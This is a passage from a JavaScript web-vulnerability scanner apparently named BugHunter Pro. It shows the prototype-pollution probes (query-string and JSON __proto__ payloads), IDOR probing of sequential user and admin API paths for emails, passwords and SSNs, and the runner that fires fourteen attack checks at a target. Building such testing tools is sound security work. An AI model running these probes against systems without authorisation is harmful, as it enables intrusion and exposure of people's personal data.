    verdict('cors', 'CORS Misconfiguration', corsIssue ? 'LIKELY_REAL' : 'FALSE_POSITIVE',
        corsIssue ? 'CORS allows untrusted origins. Data exfiltration possible.' : 'CORS properly restricts cross-origin access.');
}

// ═══════════════════════════════════════════════════════
//  13. Prototype Pollution
// ═══════════════════════════════════════════════════════
async function verifyProtoPollution() {
    header('13. Prototype Pollution');
    log('c', 'INFO', 'Testing __proto__ and constructor injection...');

    const probes = [
        `${TARGET}?__proto__[polluted]=true`,
        `${TARGET}?constructor[prototype][polluted]=true`,
        `${TARGET}?__proto__.polluted=true`,
    ];

    let protoFound = false;
    for (const url of probes) {
        const res = await req(url);
        // Check if app behavior changes or errors occur
        if (res.body.includes('polluted') && res.body.includes('true')) {
            // Distinguish reflection from actual pollution
            const baseRes = await req(TARGET);
            if (baseRes.body.includes('polluted')) {
                log('r', 'POLLUTED', `Prototype pollution persisted in subsequent request!`);
                protoFound = true;
            } else {
                log('y', 'REFLECTED', `"polluted" appears in response — likely URL reflection, not server-side pollution`);
            }
        } else {
            log('g', 'CLEAN', `${url.split('?')[1]?.substring(0, 40)} → no effect`);
        }
    }

    // JSON body test
    try {
        const jsonRes = await req(TARGET, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            data: JSON.stringify({ "__proto__": { "polluted": "bh7test" } })
        });
        if (jsonRes.body.includes('bh7test')) {
            log('r', 'JSON', 'Prototype pollution via JSON body!');
            protoFound = true;
        }
    } catch { }

    verdict('proto', 'Prototype Pollution', protoFound ? 'CONFIRMED' : 'FALSE_POSITIVE',
        protoFound ? 'Server-side prototype pollution confirmed!' : 'No prototype pollution. __proto__ params reflected in URL but not processed.');
}

// ═══════════════════════════════════════════════════════
//  14. IDOR — Insecure Direct Object Reference
// ═══════════════════════════════════════════════════════
async function verifyIDOR() {
    header('14. IDOR / Broken Access Control');
    log('c', 'INFO', 'Testing sequential ID access and auth bypass...');

    const idPaths = [
        '/api/user/1', '/api/users/1', '/api/profile/1', '/api/order/1',
        '/api/v1/user/1', '/api/v1/users/1', '/api/account/1',
        '/user/1', '/profile/1', '/admin', '/api/admin',
    ];

    const baseUrl = new URL(TARGET).origin;
    let idorFound = false;

    for (const path of idPaths) {
        const res = await req(`${baseUrl}${path}`);
        if (res.status === 200 && res.body.length > 500) {
            // Check if it returned actual user data vs generic page
            const dataIndicators = ['email', 'phone', 'address', 'password', 'ssn', 'credit', 'account_number'];
            const found = dataIndicators.filter(d => res.body.toLowerCase().includes(d));
            if (found.length >= 2) {
                log('r', 'IDOR', `${path} → 200 with data: ${found.join(', ')}`);
                idorFound = true;
            } else {
                log('g', 'OK', `${path} → 200 but generic content (${res.body.length} bytes)`);
            }
        } else {
            log('g', 'OK', `${path} → ${res.status} (${res.body.length} bytes)`);
        }
    }

    verdict('idor', 'IDOR / Broken Access', idorFound ? 'LIKELY_REAL' : 'FALSE_POSITIVE',
        idorFound ? 'Sensitive data accessible via sequential IDs without auth!' : 'API endpoints return generic pages or proper 401/403/404 responses.');
}

// ═══════════════════════════════════════════════════════
//  MAIN — Run everything
// ═══════════════════════════════════════════════════════
async function main() {
    console.log(`\n${C.b}${C.m}╔════════════════════════════════════════════════════════════════╗${C.x}`);
    console.log(`${C.b}${C.m}║  BugHunter Pro v4.0 — FULL VERIFICATION ENGINE                ║${C.x}`);
    console.log(`${C.b}${C.m}║  Target: ${TARGET.padEnd(52)}║${C.x}`);
    console.log(`${C.b}${C.m}║  Date: ${new Date().toISOString().padEnd(54)}║${C.x}`);
    console.log(`${C.b}${C.m}╚════════════════════════════════════════════════════════════════╝${C.x}\n`);

    console.log(`${C.d}Running 14 verification modules against all critical/high findings...${C.x}\n`);

    const tests = [
        verifySSTI,
        verifyXSS,
        verifySQLi,
        verifySmuggling,
        verifyPathTraversal,
        verifySSRF,
        verifyNoSQLi,
        verifyXXE,
        verifyRedirect,
        verifyCookies,
        verifyHeaders,
        verifyCORS,
        verifyProtoPollution,
        verifyIDOR,
    ];

    for (const test of tests) {
        try {
            await test();
        } catch (err) {
            console.log(`${C.r}  [ERROR] ${test.name}: ${err.message}${C.x}`);
        }
    }

    // ═══════════════════════════════════════════════════════
    //  FINAL SUMMARY
    // ═══════════════════════════════════════════════════════
    console.log(`\n\n${C.b}${'═'.repeat(64)}${C.x}`);
    console.log(`${C.b}  COMPLETE VERIFICATION SUMMARY${C.x}`);
    console.log(`${C.b}${'═'.repeat(64)}${C.x}\n`);

    const confirmed = RESULTS.filter(r => r.status === 'CONFIRMED');
    const likely = RESULTS.filter(r => r.status === 'LIKELY_REAL');
    const fp = RESULTS.filter(r => r.status === 'FALSE_POSITIVE');
    const inconclusive = RESULTS.filter(r => r.status === 'INCONCLUSIVE');

    if (confirmed.length > 0) {
        console.log(`${C.r}${C.b}  🔴 CONFIRMED VULNERABILITIES (${confirmed.length}):${C.x}`);
        confirmed.forEach(r => console.log(`     • ${r.title}: ${r.reason}`));
    }
    if (likely.length > 0) {
        console.log(`${C.y}${C.b}\n  🟡 LIKELY REAL — NEEDS MANUAL VERIFICATION (${likely.length}):${C.x}`);
        likely.forEach(r => console.log(`     • ${r.title}: ${r.reason}`));
    }
    if (inconclusive.length > 0) {
        console.log(`${C.y}\n  ⚠️  INCONCLUSIVE (${inconclusive.length}):${C.x}`);
        inconclusive.forEach(r => console.log(`     • ${r.title}: ${r.reason}`));
    }
    if (fp.length > 0) {
        console.log(`${C.g}\n  ✅ CONFIRMED FALSE POSITIVES (${fp.length}):${C.x}`);
        fp.forEach(r => console.log(`     • ${r.title}`));
    }

    console.log(`\n${C.b}  Score: ${confirmed.length} confirmed, ${likely.length} likely real, ${inconclusive.length} inconclusive, ${fp.length} false positives${C.x}`);
    console.log(`${C.d}  Completed at ${new Date().toISOString()}${C.x}\n`);
}

main().catch(err => {
    console.error(`${C.r}FATAL: ${err.message}${C.x}`);
    process.exit(1);
});
